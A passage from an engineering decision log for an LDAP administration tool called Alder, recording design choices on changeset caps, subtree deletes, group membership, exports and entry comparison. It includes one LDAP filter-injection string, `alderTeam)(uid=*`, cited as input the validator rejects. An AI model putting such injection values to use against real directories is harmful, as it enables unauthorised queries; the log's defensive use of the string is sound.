  RFC 2307 says an unprefixed `userPassword` *is* the cleartext password. The
  first implementation returned nothing for it, which hid the worst case behind
  the same blank the best case leaves — exactly backwards for the one fact this
  feature exists to surface. Found by running it: the harness's OpenLDAP has no
  default password hash configured and stores the seeded passwords verbatim,
  and Alder said nothing about it until this was changed.
- **The password policy form was cut, as planned.** Showing the scheme is the
  small honest half and answers the question that was actually asked.

### 2026-09-06 — the changeset had a bound nothing enforced

- **`maxItems: 500` was a description, not a check.** `api/openapi.yaml` declared
  it on `ChangesetRequest.changes`, with the note that a cap exists because the
  whole set is rendered and applied in one request — and neither changeset
  handler looked at the length. There is no request-validator middleware, so
  the spec's bound reached nothing.
- **It held by accident, and the accident was about to end.** The only route
  into the basket was one confirmation dialog at a time, so nobody could reach
  five hundred by clicking. Every feature that stages in bulk removes that: an
  imported document is bounded at eight megabytes, which is tens of thousands
  of records, and the changeset view previews automatically on any non-empty
  basket rather than on a button press. So the check goes in before anything
  that fills the basket, not alongside it.
- **The refusal names both numbers and what to do.** A bound that says only
  "too many" cannot be acted on: the operator needs the limit and the count.
- **`changesetSizeOK` returns a bool, and that is not the clumsier shape.**
  `badRequest` ends in `c.Status(400).JSON(...)`, and `JSON` returns nil when
  the write succeeds — so a helper returning that error hands its caller nil
  after refusing, and the handler writes a 400 and then carries on processing
  the request it just rejected. This was written the tidy way first and the
  test caught it immediately, which is the same reason `parseDNParam` returns
  `(value, ok)`.
- **Bulk staging is all-or-nothing.** `changeset.addMany` stages every change or
  none. Staging as many as fit is the tempting implementation and the wrong
  one: it leaves the basket holding part of a set that was asked for as a whole
  — a subtree missing its deepest entries, the first four hundred records of a
  document — which looks like it worked and then applies to something nobody
  chose.
- **The client's copy of the bound is a courtesy, not the enforcement.** It
  exists so a refusal happens before anything is staged rather than at preview
  time. The server decides; if the two disagree the failure is a refusal, not a
  wrong write.
- **The search results table can stage deletions.** It was one prop:
  `EntryTable` has carried the selection column and the staging bar since the
  object views shipped, and offered them only where `onStageDeletes` was
  passed. A search under an arbitrary OU could not reach what the three view
  pages could.
- **Tested at the boundary, which had never been tested at all.** No test in
  `internal/api` had ever built a fiber context; every one ran against pure
  functions. An unvalidated request is exactly the failure that shape of test
  cannot see.

### 2026-09-06 — which groups is this person in

- **The most-asked question about an account had no answer.** Membership was
  forward-only by construction: a group's members render as links, and there
  was no way back. `memberOf` appears nowhere in the codebase, and nothing in
  the API asks a reverse question.
- **It ships as a link, not a panel.** The search page already renders the
  answer as a table with row actions, and its filter is in the URL — so the
  answer is shareable, the query is visible and editable rather than hidden
  behind a button, and the whole feature is one string on `EntryView` plus a
  button. A panel with its own removal controls was the larger shape, and it is
  worth building only once the reading half has been used.
- **The filter is built in Go, not in the browser.** A DN is somebody else's
  data and the escaping rule lives in `internal/filter`; concatenating it in
  TypeScript would put that rule in a second place, next to a `esc()` helper
  whose own comment calls itself belt and braces. Tested with DNs carrying a
  comma, parentheses, an asterisk and a backslash.
- **Seven standards-track names, and only what the server defines.** member,
  uniqueMember, owner, manager, seeAlso, roleOccupant and secretary — RFC 4519
  and RFC 4524, resolved against the connected schema exactly as the view
  anchors and the membership attributes are. A sweep of every DN-syntax
  attribute would put forty terms in one filter, most of them operational, and
  ask a far more expensive question than anybody meant.
- **An attribute the directory owns is not asserted.** NO-USER-MODIFICATION or
  an operational usage means a reference nobody can remove, and a row offering
  to unpick it can only fail. `memberUid` is excluded for a different reason: it
  holds a login name, not a DN, so it cannot match a subject DN at all.
- **The seed only ever exercised one shape.** It held 307 `member` values and
  not one `uniqueMember`, `owner`, `manager` or `seeAlso` — so a conformance
  case asserting "every entry that names this person" would have passed while
  testing a single attribute. Two groups were added: one `groupOfUniqueNames`,
  which is structural on both servers and therefore keeps the seed byte
  identical, and one carrying an `owner`. The suite now asserts all three
  shapes on both servers.
- **A test that failed for the right reason.** The first conformance run
  expected `cn=platform` and got `cn=network`: the generator spreads users
  across teams by index, and user0001 lands in the second. The lookup had found
  all three references correctly; the expectation was wrong. Worth recording
  because a reverse-lookup test that asserts the wrong group would otherwise be
  fixed by loosening it.

### 2026-09-06 — a parsed document can be staged whole

- **The whole-set validation had no way of being reached from a document.**
  `changesetWarnings` reports a parent created after its child, an entry acted
  on after it is deleted, and the same DN changed twice — findings that exist
  only for a set — and the only routes into the basket were one confirmation
  dialog at a time and a table's selection. An imported document is the place
  multi-record work actually comes from, and it could reach none of it.
- **"Stage the remaining N", not "Stage all".** A record already applied from
  this panel, or already in the basket, is not staged again, and the button says
  the number it will act on rather than the number on screen.
- **A record is in exactly one of three states, and staged disables its own
  button.** This closes a hazard that predates the feature: the panel tracks
  applied records in local state, and a changeset applied from the changeset
  view never writes back into it. Two live routes to the directory for one
  record is a record you can apply twice — harmless for an add, which fails with
  entryAlreadyExists, and silent for a delete or a replace.
- **Staging is bounded by the same cap as everything else,** and refuses the
  whole document rather than a prefix. A document is a set: staging the first
  four hundred records of it and stopping produces something that looks like it
  worked.
- **The refusal is worded once.** `stageChanges` is shared with the table
  selection, because both refuse for the same reason and two callers explaining
  the same limit differently is how a bound stops reading as one rule.
- **The confirmation is moved, not skipped.** Every record's LDIF and warnings
  are already on screen before the button is reachable, and the changeset
  re-renders the combined document before a single Apply. That is the shape
  already blessed for a table's bulk selection.
- **Nothing about applying changed.** `/changeset/apply` still walks the set one
  record at a time through `Session.Apply`, and still halts at the first
  failure, which the view says in as many words.

### 2026-09-06 — deleting a container

- **Alder told the operator what to do and gave them no way to do it.** The
  result-code hint has said, since v0.6.1, that "the entry has children, and a
  directory removes entries one at a time from the bottom" — and there was no
  route to that anywhere in the product.
- **It counts before it walks.** `GET /count` is a bounded search asking for no
  attributes, so it is cheap, and it is the thing that makes the refusals
  possible. The number is shown before anything is staged.
- **Four refusals, and the default is to refuse.** No paging on the server; a
  count that came back truncated; a subtree larger than what is left in the
  changeset; and nothing underneath at all. Each prevents the same outcome — a
  partial subtree delete, which removes the leaves it reached and leaves every
  container standing, a state worse than not having started and one the
  operator cannot see coming.
- **That logic is a pure function with its own tests.** It was written inline in
  the dialog first, and verifying it meant driving a browser into a state where
  the basket was nearly full — which is the wrong way to test the safety logic
  of the most destructive action in the application. `checkSubtree` is now
  `lib/subtree-refusal.ts`.
- **Ordering is by depth, deepest first, and that is sufficient.** A child
  always has more RDNs than its parent, so descending depth puts every child
  ahead of every ancestor without building the tree. Entries at equal depth in
  different branches are unordered with respect to each other, which is correct:
  neither is the other's parent.
- **`splitDN` is no longer display-only, and its comment now says so.** Counting
  its components is what orders the deletions, so an RDN with an escaped comma
  counted naively would look a level deeper than it is and be staged ahead of
  its own children. The harness holds such an entry precisely because tools get
  this wrong, and there is now a test for it.
- **It stages DNs and nothing else.** The walk asks for `1.1`, so a subtree of
  three hundred entries does not pull three hundred entries' worth of values
  into the browser to be thrown away.
- **The copy says the run halts.** `/changeset/apply` stops at the first failure
  and leaves the rest staged; a subtree delete is exactly where somebody would
  otherwise assume all-or-nothing.
- **A test that failed on a locale, not on logic.** The first refusal test
  asserted "10,000" and got "10 000": the message is formatted with
  `toLocaleString`, which is right — a thousands mark belongs to the reader —
  and the assertion was wrong to hardcode one.

### 2026-09-06 — the columns you asked for, and the file they make

- **The candidate columns are computed on the server, and this is a correctness
  decision rather than a preference.** The set has to be walked *down* the class
  tree — over every class the view's filter matches — not along the anchors'
  superior chains. `person` permits no `mail` and `inetOrgPerson` does, so the
  superior walk drops the column people came for. That is the bug the object
  views were fixed for on 2026-09-05, and repeating the walk in the browser is
  exactly how a second copy of the rule would drift from the first.
- **There was no route to a site attribute at all.** `employeeNumber`, a
  cost-centre attribute, anything a directory owner added — none of it could
  appear in any table. The users view now offers 65 candidates on OpenLDAP and
  56 on 389 DS, against 5 shown by default.
- **The chosen columns are part of the search's cache key,** so choosing one
  re-runs the search asking for it. Without that a column added after the fact
  shows a dash in every row, which reads as "this directory holds no such value"
  rather than "nobody asked for it" — the two are indistinguishable on screen
  and only one of them is true.
- **The choice lives in the tab and nowhere else.** A stored column preference
  is server-side state in an application that has none, which the changeset
  decision already settled.
- **`GET /export/ldif` takes a filter,** parsed by `internal/filter` and never
  pasted, so a table can export what it is showing. Before this the only
  exports were one entry or a whole subtree, and "the thirty people I just
  searched for" — the thing that actually goes in a ticket — could only be
  assembled by hand.
- **The filter goes in the file's header.** A filtered export describes
  something narrower than its base, and a file that does not say so reads as
  the whole of it later, which is the same failure the truncation warning
  already guards against.
- **Nothing matched is not a 404.** Without a filter, no entries means the base
  is not there. With one it means the base exists and holds nothing matching —
  a different thing to be told, and not a missing entry.
- **`format=ansible` was deliberately left out.** It rides in on this
  parameter's coat-tails and does not deserve to: `community.general.ldap_entry`
  with `state: present` asserts existence and does not reconcile an entry that
  already exists, so a playbook rendered from live content is "recreate these if
  absent" rather than "enforce this". It needs its own design, its own
  server-side attribute sanitiser and parent-first ordering, and its own
  decision.

### 2026-09-06 — the referenced-by panel

- **A search says which entries matched, never which term matched.** The link
  shipped alongside "referenced by" answers "what names this entry", and that
  is the whole answer for reading. It is half of it for removing: unpicking a
  reference is a delete of one value of one *named* attribute on the
  *referring* entry, and `uid=user0001` in the harness is a `member` of one
  group, a `uniqueMember` of another and the `owner` of a third. Offering a
  Remove button without knowing which of those a row is would be guessing at a
  write, so `GET /references` does the matching and reports the attribute.
- **The matching happens on the server, where the values already are.** The
  alternative is sending every reference attribute of every matching entry to
  the browser to be compared and thrown away, and a group with five hundred
  members is five hundred DNs that never need to cross the wire.
- **References are compared as DNs, not as strings.** A directory may return a
  reference spelled differently from the entry's own DN — a different case in
  an attribute name, a different escaping of the same value — and a string
  comparison would report no reference where there is one. Under-reporting is
  the worst available answer to "what would break if I deleted this", so the
  comparison is the one the directory itself would make.
- **`uniqueMember` is trimmed at its `#uid` suffix, and not only when the DN
  parser refuses the value.** RFC 4517's Name and Optional UID is a DN with an
  optional bit string appended, and `#` is only special at the *start* of an
  RFC 4514 value — so `dc=test#'01'B` parses perfectly happily as a naming
  attribute whose value ends in a bit string. Retrying the comparison only on a
  parse error would therefore skip exactly the syntax the retry exists for.
  A test caught this; the first version of the code had it wrong.
- **The removal names the value the directory stores, not the subject's DN.**
  `uniqueMemberMatch` compares the UID part as well, so deleting the bare DN
  where the stored value carries a suffix matches nothing — and the directory
  reports the modification a success while the reference survives it. That is
  why `Reference` carries `value` and not just `dn` and `attribute`.
- **The panel keeps the link, as "Open as a search".** The link's own argument
  was that a filter in the URL is shareable and editable where a panel is not,
  which is still true and still worth having — and it is the answer when the
  bounded search truncates.
- **The bound is 200, and truncation is said out loud.** A list of references
  that quietly omits some is worse than no list at all, because it is read as
  "this is everything" by someone about to delete an entry.

### 2026-09-06 — bulk staging is in scope, and the line says where entries come from

- **The scope list said "bulk or CSV provisioning" and the software had grown
  three ways to stage many changes at once.** That is the shape the `cn=config`
  entry already records: a line in the list was contradicted by the code, and
  the fix was to correct the line rather than the software. Doing it before
  someone reads the list and closes a pull request over it is the cheap moment.
- **The distinction is where the entries come from, not how many there are.**
  Alder stages what the operator authored or what the directory already holds —
  a subtree's deletions, a parsed document, a table's selected rows. It does not
  generate entries from a spreadsheet or a feed, and that is what the excluded
  line means; it now says so instead of leaving a reader to infer it from a
  count.

### 2026-09-06 — the changeset cap is 2000, and the number was measured

- **500 blocked the case it cost least to allow.** A container delete of 600
  entries could not be staged at all, and a delete is the smallest record the
  changeset can hold — two lines of LDIF. The cap was refusing a legitimate,
  cheap operation while a 500-record bulk *modify*, which costs half again as
  much to render, was allowed.
- **The number came from measuring the thing the cap protects,** which is one
  `/changeset/preview` request rendering every record's LDIF, the combined
  document and the playbook. Against the harness: 500 deletes is 0.85 MiB and
  0.19s; 2000 deletes is 3.3 MiB and 0.14s; 2000 modifies — the heaviest shape
  — is 4.9 MiB and 0.18s. Server time is not the constraint at any of these
  sizes; response size is, and a few MiB to a browser on a LAN is not a reason
  to refuse a real container.
- **A cap is a guard against absurdity, not a review-quality mechanism.**
  Nobody reads 2000 LDIF records one at a time, and the changeset never asked
  anybody to: a subtree deletion is reviewed as a set — this subtree, this many
  entries, deepest first — which is why the count and the ordering are what the
  panel leads with. Choosing the number as "the most a human can review" would
  be choosing it for a review that does not happen that way.
- **One over the limit is still refused, and refused before any work.** 2001
  records returns 400 in 0.05s, naming both the limit and how far over the
  request is. That refusal is what makes the bound honest, and it is why the
  number can be raised again later without anything becoming unsafe.
- **Three files hold this number** — the Go constant, `maxItems` in the spec,
  and the SPA's `maxStagedChanges` — and two tests exist solely to fail when
  they drift apart. They were updated with it.

### 2026-09-06 — the search, as the command you would have typed

- **Rendered by the server, for the same reason the LDIF preview is.** The
  browser holds the filter as it was typed; the server holds the filter it
  parsed and actually sent, and normalising it is the entire point of parsing
  it. A command built from the typed text would describe a different search
  from the results sitting beside it — which is the one thing this product
  cannot do.
- **A field on `SearchResponse`, not a new endpoint.** The search already
  happened and the server already holds the base, scope, parsed filter, limit
  and attribute list; there is nothing to ask for. It also cannot drift from
  the search that produced it, because it is produced by the same request —
  the same argument as `referencedByFilter` on `EntryView`.
- **`-W`, never `-w`.** The password prompts. It is not in the string, and a
  test asserts that `-w`, the flag that takes one on the command line, never
  appears. This is a new surface that could have carried a credential out of
  the session, and it is the reason the renderer takes a `commandTarget` rather
  than the session itself.
- **The command reproduces what the session did, not what it should have
  done.** A session that skipped verification emits `LDAPTLS_REQCERT=never`,
  and one given a private CA gets a comment saying the bundle has to be
  installed or named — the bytes cannot go on a command line, and a command
  that omits them fails with a certificate error the reader then has to
  diagnose. StartTLS gets `-ZZ` rather than `-Z`, because the single form
  continues unencrypted when the upgrade fails, which is not what Alder did.
- **Arguments are shell-quoted, and that is the same class of bug as the rest
  of this codebase.** A DN carries commas and spaces, a filter carries
  parentheses and ampersands; pasted unquoted, one of them does something other
  than it appears to. `=` and `,` are not shell metacharacters, so ordinary DNs
  come out unquoted and readable, and everything else is single-quoted with the
  `'\''` dance for an apostrophe.
- **Verified by running it.** The emitted command, given to a real `ldapsearch`
  in the harness, returned the same twelve entries the API did.

### 2026-09-06 — three pieces of debt, cleared

- **`NewEntryDialog` is gone.** It was exported from `entry.tsx`, imported by
  nothing, superseded by `CreateEntryDialog`, and it was the last place in the
  SPA that built a DN by string concatenation and split an RDN on `=`. Dead code
  that breaks a hard rule is worse than dead code: it is a worked example of the
  wrong way, sitting in the file somebody copies from.
- **The filter builder validates the attribute rather than escaping it.** It
  escaped the value and interpolated the attribute name raw, into a free-text
  box. That was never a hole — the server parses and rebuilds every filter, so
  nothing malformed reaches the directory — but it let the builder write a
  filter that read as one query and described another, into a box the operator
  is invited to trust and edit. Escaping was the wrong fix: RFC 4515 escaping is
  for assertion values, and an attribute holding a parenthesis is not a name
  needing escaping, it is not a name. So a clause whose attribute cannot be an
  attribute description is marked in the row and left out of the filter.
- **The builder's logic moved to `web/src/lib/filter-builder.ts` with tests,**
  which is what made the above testable rather than a claim.
- **`capabilitiesView` now has a test that fails when it falls behind.** The
  mapping is hand-written and nothing kept it in step with the struct it maps;
  a field the driver fills and the wire drops is invisible in the worst way —
  correct back end, green tests, absent feature. That has cost three debugging
  sessions. Every `directory.Capabilities` field must now either change the
  rendered view or be named in `notOnTheWire` with a reason, and the allowlist
  is itself checked for names that no longer exist. Five fields are excused:
  the two vendor fields ride on `SessionInfo`, and `StartTLS`, `AllOperional`
  and `SupportedLDAPVersion` answer questions the browser does not ask.
- **The guard was verified by breaking it.** Dropping the `WhoAmI` mapping makes
  it fail and name the field and the file. A guard that has never failed is a
  guard nobody has checked.

### 2026-09-06 — the Ansible export of live content, settled

- **`ldap_entry` with `state: present` does not converge, so a playbook made of
  it alone is a lie.** It asserts an entry exists and creates it when it does
  not, then stops: run it against an entry that exists holding entirely
  different attributes and it reports "ok" and changes nothing. A file generated
  from live content, named like a playbook, that silently does not enforce what
  it lists is worse than no file — somebody runs it, sees green, and believes
  the directory matches it. Of the two options this decision was parked on, the
  converging one was taken rather than the disclaimer.
- **Each entry becomes two tasks:** `ldap_entry` to bring it into existence, and
  `ldap_attrs` with `state: exact` to bring the listed attributes to exactly
  those values. `exact` is the state `stateFor` already maps a replace onto, so
  this is the existing vocabulary used for the existing meaning.
- **`Task(ChangeRecord)` was deliberately left alone.** It renders a change the
  operator authored and has not applied, and its LDIF and Ansible renderings
  must describe the same change — an `add` is a create in both, and making the
  Ansible converge would have broken exactly the invariant that package exists
  to hold. Enforcement is a different job on different input: entries as they
  are, with no change record anywhere in sight. Hence a separate renderer,
  `EnforceTasks`, rather than a flag on the old one.
- **Ordered parent first, because a DN is a slice of RDNs and depth is its
  length.** A search returns the server's order, not the tree's, and
  `ldap_entry` cannot create a child under a parent that does not exist yet — an
  unordered playbook fails on its second task against an empty directory, which
  is the case somebody generates one for. Sorting is stable, so entries at one
  depth keep the order the directory gave them.
- **`/export/ansible`, not `format=ansible` on `/export/ldif`.** The obvious
  change was the parameter; it would have left the URL saying "ldif" while
  returning YAML. The two are also not one operation with two serialisations: an
  LDIF export transcribes entries, this asserts what they should be, which is
  why only one of them is ordered and only one of them drops attributes.
- **There is no "include sensitive" option, and that asymmetry is the point.**
  LDIF export offers one because recreating an entry elsewhere is a real reason
  to carry a hash. A playbook is a file destined for a repository, and the
  same argument does not transfer. Operational and `NO-USER-MODIFICATION`
  attributes are dropped too: a task enforcing one fails on every run against a
  server doing its job.
- **Verified with the real tool.** The generated file parses as YAML and passes
  `ansible-playbook --syntax-check` with `community.general` installed. Nothing
  was run against the harness.

### 2026-09-06 — the format choice reaches the tables

- **The playbook export shipped where it was least useful.** The entry page had
  the choice and the tables did not, which left "the thirty people I just
  searched for, as a playbook" unreachable — and that is the set worth
  enforcing. A single entry rarely is.
- **A menu, not the entry page's dialog.** There is one decision to make here.
  The base, scope and filter are not choices: they are the search already on
  screen, which is the whole reason for exporting from a table rather than from
  a subtree that happens to contain it. A dialog would ask for confirmation of
  things nobody chose.
- **One component for both tables, and `exportUrl` in `objects.tsx` went with
  it.** Two call sites building the same URL by hand is how they come to
  disagree about which parameters an export takes — and a third would have
  arrived the next time a table did.
- **The truncation warning was already right, and is what makes this safe.** The
  users view stops at 200; a playbook of those 200 says in its header that the
  result was truncated and does not describe the whole subtree. Without that,
  enforcing a partial export would silently describe a directory nobody has.

### 2026-09-07 — the HTTP layer gets tested, and the object views get a limit

- **Nothing had ever exercised a handler.** The conformance suite sits *below*
  them, driving the Driver against two real servers; the unit tests sit *beside*
  them, covering the pure functions they call. Between the two was the layer
  that decides what a browser actually receives — routing, parameter parsing,
  the guards, and the shape of the JSON. Of 37 functions on `*Server`, two were
  named by any test. That is the layer where a correct back end has been
  invisible three times.
- **A fake `directory.Session`, not a mock.** Handlers are judged by what they
  return, not by which methods they happened to call. The tests build a `Server`
  directly — same package — so no test-only door has to exist in production
  code, and they need no Docker, so they run on every `go test ./...` rather
  than only where a harness exists.
- **The guards were verified by breaking them.** Disabling the read-only check
  makes the test fail *and* print the write that reached the directory;
  disabling the sensitive-attribute branch makes the entry test fail with the
  hash in the browser. A guard that has never failed is a guard nobody has
  checked.
- **The password test asserts on the secret, not on field names.** An earlier
  draft matched `"password"` in the body and failed on `passwordModify`, which
  is a capability the browser needs. The session now carries a sentinel value
  and the test asserts that value never appears in any response.
- **The object views take the limit from the URL, like the search page.**
  `pageLimit = 200` was hardcoded with no control anywhere. Once the export and
  the playbook started taking the view's own limit, that silent 200 stopped
  being a cap on what you could see and became a cap on what you could take
  away: the Users view showed 200 of 305 accounts and exported 200. It is the
  same `limit` parameter the search page has always used, so a link to a bigger
  page is a link like any other.
- **The limit commits on blur or Enter, not on each keystroke.** It goes in the
  URL, and a half-typed number there is a history entry nobody wanted and a
  search nobody asked for.

### 2026-09-07 — import reconciles an entry that already exists

- **A content record is an add, and a directory refuses an add for an entry
  that exists.** That is correct, and it made the second half of an
  export/edit/import loop fail on every record — the loop whose first half
  Alder had just spent two releases building.
- **The document is not the whole truth about the entry.** Reconciling replaces
  the attributes the record names and leaves every other attribute exactly as
  it is. An export omits `userPassword` always and operational attributes by
  default; treating a file's silence as "remove it" would delete a password
  because nobody wrote it down. This is the one rule the whole feature rests on
  and it is asserted at all three levels of the tests.
- **An unchanged round trip produces no changes, not a page of no-op
  modifications.** A change that does nothing still has to be read and
  confirmed, and there is nothing there to confirm. The DNs that already match
  are reported instead.
- **Values are compared byte for byte, not by the attribute's matching rule.**
  A caseIgnoreMatch rule would call "Bob" and "bob" equal, and Alder would then
  decline to write a correction somebody deliberately made in the file. The
  case that has to be silent is the round trip, where values come back from the
  same server byte for byte — verified on both servers rather than assumed.
- **Attributes the directory owns are skipped and reported.** Enforcing one
  fails the whole record; dropping it silently would let the file mean
  something other than it says.
- **Only content records are reconciled.** A `changetype` record already says
  what it wants done, and rewriting it would be inventing an intent the document
  does not carry.
- **Three levels of test, on purpose.** The unit tests cover the decision
  logic; the HTTP tests cover the endpoint, using the harness added the same
  week; and a conformance test checks the three things about a *real* directory
  the design depends on — that written values come back byte-identical, that
  replacing an attribute with its own values is accepted, and that a modify
  naming only `mail` leaves `userPassword` intact. The last one is the safety
  claim, and it now holds on OpenLDAP and 389 DS rather than in principle.

### 2026-09-07 — expanding a group's membership

- **A member list answers the question only while no member is a group.**
  `cn=everyone` in the harness lists five members and contains no people —
  every one of the five is itself a group, and three hundred people are in it.
  The entry view was showing the five and calling it the membership.
- **Each member carries the chain of groups that reached it.** That is the part
  a flat list cannot give, and the part somebody needs in order to remove an
  unwanted member from the *right* group rather than the outermost one.
- **A cycle is a property of the path, not of everything seen.** The first
  version compared against every DN already recorded, which meant the root
  group — never in the result list — could not be recognised when a descendant
  named it, and a two-group loop went unreported. Reaching a group that is on
  the branch you came down is a cycle; reaching one already visited on a
  different branch is somebody in two teams, which is ordinary.
- **Everything unresolvable is reported rather than dropped:** a member DN whose
  entry cannot be read is the dangling reference the referenced-by panel exists
  to prevent, seen from the other side; `memberUid` holds a login name and
  `memberURL` a search, so neither can be followed to an entry, and saying so
  beats reporting the group as empty.
- **A member has to be read with the membership attributes.** Reading only
  `objectClass`, `cn` and `uid` made every nested group look empty and the walk
  stop one level short *while reporting success* — five groups found and nobody
  inside them. The live harness caught it; the unit tests could not, because the
  fake returned whole entries regardless of what was asked for. The fake now
  honours the attribute list, and reintroducing the bug fails two tests.

### 2026-09-09 — comparing two entries

- **A naive diff answers "why does this account work and that one not" badly in
  three specific ways,** and avoiding those is most of the feature. It compares
  what is *present*, so an attribute one entry's classes require and it does not
  hold is invisible — and that absence is frequently the whole answer. It
  compares bytes, so two DNs naming one entry in different case read as a
  difference the directory does not agree with. And its instinct is to show both
  sides of everything, which for `userPassword` is what rule 6 forbids.
- **Each side is annotated from its own object classes,** which the two entries
  need not share. `sn` is required on an inetOrgPerson and not permitted at all
  on an organizationalUnit, and reporting that as a plain "only on the left"
  hides the reason.
- **Presence is reported for a sensitive attribute; equality is not.** `/entry`
  already says a password is set, so saying so here reveals nothing new — but
  reporting whether two entries hold the *same* hash would make the product an
  oracle about password material it offers nowhere else. The row is marked
  `comparable: false`, and a test asserts the verdict does not change with hash
  equality. This was the one call the design flagged for a human; it is
  deliberately the conservative side and is additive to reverse.
- **DN-valued attributes are compared as DNs; everything else byte for byte.**
  The narrow exception `references.go` already justified twice. Checked by
  syntax OID rather than by `KindOf`, because Name-and-Optional-UID — which is
  what `uniqueMember` carries — maps to `KindString`, so a `Kind == KindDN` test
  misses exactly the attribute most likely to differ only in spelling.
- **The union is keyed on the attribute description, options included.**
  `foldName` folds `schema.BaseName` and drops options, so keying on it would
  merge `userCertificate;binary` with `userCertificate` into one row and call
  two distinct attributes "same". `foldDescription` sits beside it and keeps
  them.
- **Operational attributes are ordered last, not dropped.** `entryUUID` and
  `modifyTimestamp` always differ and are almost always noise, but
  `pwdAccountLockedTime` is operational and is sometimes the entire answer.
- **The fake session now answers Read per DN.** It returned the same entry for
  every DN, so a handler that read one entry twice — and confidently reported no
  differences — would have passed every test. Breaking the handler that way now
  fails, naming the DN it read twice.

### 2026-09-09 — the value inventory, and what it refuses to claim

- **It is a tally over a bounded search, so it never claims to describe the
  directory.** Rule 4 admits no unbounded search, so every number is scoped to
  the entries *examined* and `truncated` says the bound was reached. A tally
  that quietly summarises a truncated result set is not a weaker answer than
  the truth; it is a confident wrong one, and this feature is worth having only
  if it is trusted. The response deliberately has no field describing the
  directory, because a bounded search cannot produce one.
- **Sensitive attributes are refused before the search runs, not filtered out
  of the result.** That is the difference between never reading a password and
  reading every password and choosing not to say. `KindOf` marks an attribute
  sensitive even where the schema does not define it, so an unknown
  `sambaNTPassword` is refused too.
- **The attribute name goes through the filter builder's own RFC 4512 check**
  rather than a second validator written here, so `alderTeam)(uid=*` dies
  before anything is searched.
- **Singletons are the headline number.** A value one entry holds among three
  hundred is usually a misspelling of one that ninety hold, and that is the
  question this feature exists to answer.
- **Values are compared as bytes, and two spellings are two rows.** Folding
  them would invent an equality the directory never agreed to — and the whole
  point is to show that `Platform` and `platform` are both in there.
- **The tail is counted, not dropped.** Beyond the row cap, the remaining
  distinct values and the entries holding them are reported as a remainder;
  `distinctValues` stays exact regardless of how many rows are rendered.
- **A refused attribute is a 400, not a new error code.** The `Error.error`
  enum has no member for this and adding one would touch every client for a
  case the existing `bad_request` already describes correctly.

### 2026-09-09 — the jump palette parses, and never guesses

- **It parses and never searches.** `internal/dn` and `internal/filter` are the
  authorities on what these strings are, and a regex in the browser would drift
  from them the first time either grew a case — the same argument that keeps the
  LDIF preview server-side. But probing the directory to see whether an entry
  exists would turn every keystroke into a read, to answer a question the
  operator is about to answer by pressing enter. So `/resolve` touches no
  directory at all.
- **An ambiguous input returns both destinations rather than a guess.**
  `cn=platform` is a valid one-component DN *and* almost certainly a request to
  find something called platform. Choosing between those would be wrong about
  half the time, and offering both is also the only version of this that can be
  explained to somebody.
- **The search for a one-component DN is for what it names, not for its text.**
  The first version built `(cn=*cn=platform*)` — entries whose `cn` contains the
  literal string "cn=platform", which nobody has ever wanted. It now emits
  `(cn=platform)`, honouring the attribute the operator named as well as the
  value. The live harness caught this; the test did not, because it asserted
  only that both destination kinds came back. It asserts the filter now.
- **A multi-valued RDN is a DN and nothing else.** There is no single name in
  `cn=alice+ou=people` to search for, so only the entry destination is offered.
- **A half-typed filter offers nothing.** An input that opens a parenthesis and
  does not parse is a filter somebody is still typing; offering to search for
  the literal text "(objectClass=" would be nonsense.
- **The schema browser was deliberately left out of this feature.** Deep-linking
  to a definition means lifting the schema browser's internal section and
  selection state into the URL, which changes the application's single
  navigation primitive — a change worth making on its own terms, not as a side
  effect of a palette.

### 2026-09-09 — 1.0, and what it promises

- **1.0 is a promise about the output, not a claim that the work is finished.**
  The ten items in section 2 of `CLAUDE.md` all ship, and the tool writes to
  directories other systems authenticate against. `0.x` told an operator "this
  may break you", which had stopped being true of the write path around M3 and
  was actively discouraging the adoption the project wants. `docs/COMPATIBILITY.md`
  states what is covered and, as importantly, what is not.
- **The LDIF and the Ansible are the first surface named, ahead of the HTTP
  API.** The API is what the SPA talks to; the generated files are what somebody
  commits to their infrastructure repository and reviews as a diff six months
  later. A rendering change that reorders attributes breaks every one of those
  diffs at once without being wrong about anything, and nothing in the project
  guarded that until the golden files landed.
- **`bump-minor-pre-major` came out of the release-please configuration,** and
  that is a substantive part of what 1.0 means here rather than a tidy-up. Under
  it a breaking change and a new feature produced the same minor bump, so the
  version number could not say the thing a version number is for. It could not
  have carried the promise above while that setting stood.
- **`info.version` in `api/openapi.yaml` is the contract's version, not the
  binary's,** and the document now says so. It read `1.0.0` while the product
  shipped `0.12.x`, which was not a lie so much as an unanswered question; two
  fields called "version" in one repository need to say which is which.
- **A withheld comparison is its own status, not `same` with a flag beside it.**
  `/compare` reported `status: same` and `comparable: false` for an attribute it
  had deliberately not compared. Every client that read only the status — ours
  included — concluded the two passwords matched: the "only what differs" filter
  dropped the row entirely, so an operator asking what was different was told
  nothing about the one attribute the server could not answer for. `withheld` is
  now a status of its own, `comparable` is gone as redundant, and the counts
  gained a fifth bucket so they still account for every attribute. Done before
  1.0 precisely because an enum value and a removed field are free now and a
  major bump afterwards.
- **`/api/v1/source` is covered by the promise despite sitting outside
  `openapi.yaml`.** It carries the AGPL section 13 offer and must answer without
  a session, which is why it is registered directly. The compatibility document
  names it rather than letting the generated file's boundary silently decide
  what is binding.
- **Still out of scope, and still not built:** ACL or `cn=config` editing beyond
  the schema subtree, any multi-user concept, SSO, a persisted audit log, other
  drivers, bulk provisioning, self-service, a database. 1.0 does not widen
  section 2; it fixes the meaning of the number in front of it.

### 2026-09-10 — telling "denied" from "absent"

- **A read cannot report a one-sided attribute honestly, so the server is asked
  directly.** An attribute the access rules forbid is missing from a search
  result exactly as one the entry does not hold is; nothing on the wire marks
  the difference. `/compare` therefore reported an attribute it had been denied
  on one side as `leftOnly` — a statement about the directory, and the one an
  operator acts on, since "only on the left" is what somebody reads before
  copying a value across.
- **Compare is the operation that distinguishes them, and both target servers
  agree.** `no such attribute` for absent, `insufficient access` for denied,
  measured on OpenLDAP and 389 DS before any code was written and pinned in the
  suite. Had they disagreed, the fix would have been to weaken what `/compare`
  claims rather than to detect anything.
- **`Session.VisibilityOf` is a new method on the core abstraction.** Adding to
  section 6's interface is not free, and the alternative — a Compare reachable
  only through the LDAP driver — would have put a protocol detail in the
  handler and made the question unanswerable for any future driver. The
  question itself ("may this identity see this attribute here") is not
  LDAP-specific.
- **Only one-sided rows are probed, and at most fifty.** A row answered by
  values both sides returned needs nothing from the server, so two entries that
  differ only in their values cost no round trips at all. Two entries of
  different structural classes can differ in dozens of attributes, and past the
  cap the comparison says it stopped rather than spending unbounded time.
- **A failed probe leaves the row as it was.** The extra question is an
  improvement on the answer, not a precondition for it; a comparison that failed
